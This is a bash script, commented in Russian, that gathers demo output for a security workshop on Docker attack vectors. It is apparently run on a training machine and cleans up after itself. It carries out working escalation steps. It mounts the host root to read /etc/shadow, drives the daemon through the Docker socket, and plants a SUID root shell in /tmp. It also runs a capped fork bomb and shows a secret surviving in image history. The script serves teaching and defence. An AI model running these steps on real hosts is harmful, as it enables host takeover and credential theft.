#!/usr/bin/env bash
# Воспроизводимый сбор вывода для демо воркшопа «Docker — векторы атак».
# Запускать на УЧЕБНОЙ машине / WSL2. Скрипт САМ убирает за собой.
#
# Здесь только то, что снимается НАДЁЖНО и без вреда хосту. СОЗНАТЕЛЬНО отсутствуют:
#   - fork-бомба БЕЗ лимитов (положит хост),
#   - открытый TCP 2375,
#   - userns-remap (требует правки daemon.json + рестарт docker).
# Их результат на слайдах — canned, помечен как «снятый заранее».
#
# ⚠️ Задание про SUID кладёт на хост рабочий root-шелл /tmp/rootshell — скрипт
#    удаляет его тем же шеллом (у него root). Если прервать скрипт — удалите вручную.
set -uo pipefail
cd "$(dirname "$0")/.."
EX=exercises
line() { printf '\n########## %s ##########\n' "$1"; }

line "SETUP: кто мы и в какой группе"
whoami; id; groups

line "VECTOR 0: общее ядро + контейнер = root"
echo "--- host uname ---";   uname -a
echo "--- alpine uname ---"; docker run --rm alpine uname -a
echo "--- alpine id ---";    docker run --rm alpine id

line "VECTOR 1: docker group = root (запись на хост от root)"
docker run --rm -v /tmp:/tmp alpine sh -c "echo 'HACKED by container' > /tmp/pwned.txt"
cat /tmp/pwned.txt
ls -la /tmp/pwned.txt
echo "--- чтение /etc/shadow хоста через контейнер (хэши отредактированы для слайда) ---"
docker run --rm -v /:/host alpine chroot /host sh -c "head -3 /etc/shadow"

line "VECTOR 2: docker socket (управление хостом изнутри контейнера)"
echo "--- docker ps через смонтированный сокет (имена контейнеров санитизируются) ---"
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli docker ps
echo "--- тот же daemon через ЧИСТЫЙ HTTP API, без docker CLI ---"
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock alpine \
  sh -c "apk add -q curl && curl -s --unix-socket /var/run/docker.sock http://localhost/version | head -c 220; echo"

line "VECTOR 3: SUID escalation (контейнер кладёт root-шелл на хост)"
docker build -q -t suid-demo "$EX/03-suid-escalation" >/dev/null
docker run --rm -v /tmp:/persist suid-demo
echo "--- ls -la /tmp/rootshell (буква 's' = SUID, владелец root) ---"; ls -la /tmp/rootshell
echo "--- запускаем от обычного пользователя -> становимся root ---"
printf 'id\nwhoami\nexit\n' | /tmp/rootshell
echo "--- уборка root-шелла (через него же) ---"
printf 'rm -f /tmp/rootshell /tmp/pwned.txt\nexit\n' | /tmp/rootshell
ls -la /tmp/rootshell 2>&1 | head -1

line "VECTOR 4: fork bomb — механизм --pids-limit (benign, читаемо)"
echo -n "cat /sys/fs/cgroup/pids.max при --pids-limit 30  -> "; docker run --rm --pids-limit 30 alpine cat /sys/fs/cgroup/pids.max
echo -n "без --pids-limit                                  -> "; docker run --rm alpine cat /sys/fs/cgroup/pids.max
echo -n "host /proc/sys/kernel/pid_max (общий пул)         -> "; cat /proc/sys/kernel/pid_max
echo "--- сам bomb с лимитом: хост не задет ---"
docker build -q -t forkbomb "$EX/04-fork-bomb" >/dev/null
docker rm -f bomb-test >/dev/null 2>&1 || true
docker run -d --name bomb-test --pids-limit 30 --memory 64m --cpus 0.25 forkbomb >/dev/null
sleep 2; echo -n "load average после запуска: "; uptime | sed 's/.*load average/load average/'
docker rm -f bomb-test >/dev/null 2>&1 || true

line "VECTOR 5: разведка образов — секрет остаётся навсегда"
docker build -q -t leaky-app -f "$EX/05-image-recon/Dockerfile.leaky" "$EX/05-image-recon" >/dev/null
echo "--- секрет в истории образа ПЛЕЙНТЕКСТОМ (хотя потом был RUN rm) ---"
docker history --no-trunc leaky-app | grep -o 'echo "DB_PASSWORD=[^"]*"' | head -1
echo "--- в финальной ФС файла нет: ---"
docker run --rm leaky-app ls /credentials.txt 2>&1 | head -1
echo "--- Trivy secret-scan финального образа: удалённый секрет НЕ находит ---"
trivy image --scanners secret --quiet leaky-app 2>/dev/null | grep -E "leaky-app|Secrets" | head -3
echo "--- НО секрет, доживший до финального образа, Trivy ловит (демо-образ) ---"
rm -rf /tmp/tsecret && mkdir -p /tmp/tsecret
printf 'FROM alpine:3.19\nRUN mkdir -p /app && printf "GITHUB_TOKEN=ghp_16C7e42F292c6912E7710c838347Ae178B4a\\n" > /app/.env\nCMD ["true"]\n' > /tmp/tsecret/Dockerfile
docker build -q -t secret-survives /tmp/tsecret >/dev/null
trivy image --scanners secret secret-survives 2>/dev/null | grep -iE "CRITICAL: GitHub|/app/.env:1" | head -2
rm -rf /tmp/tsecret

line "CLEANUP"
docker rmi suid-demo forkbomb leaky-app secret-survives >/dev/null 2>&1 || true
echo "done."
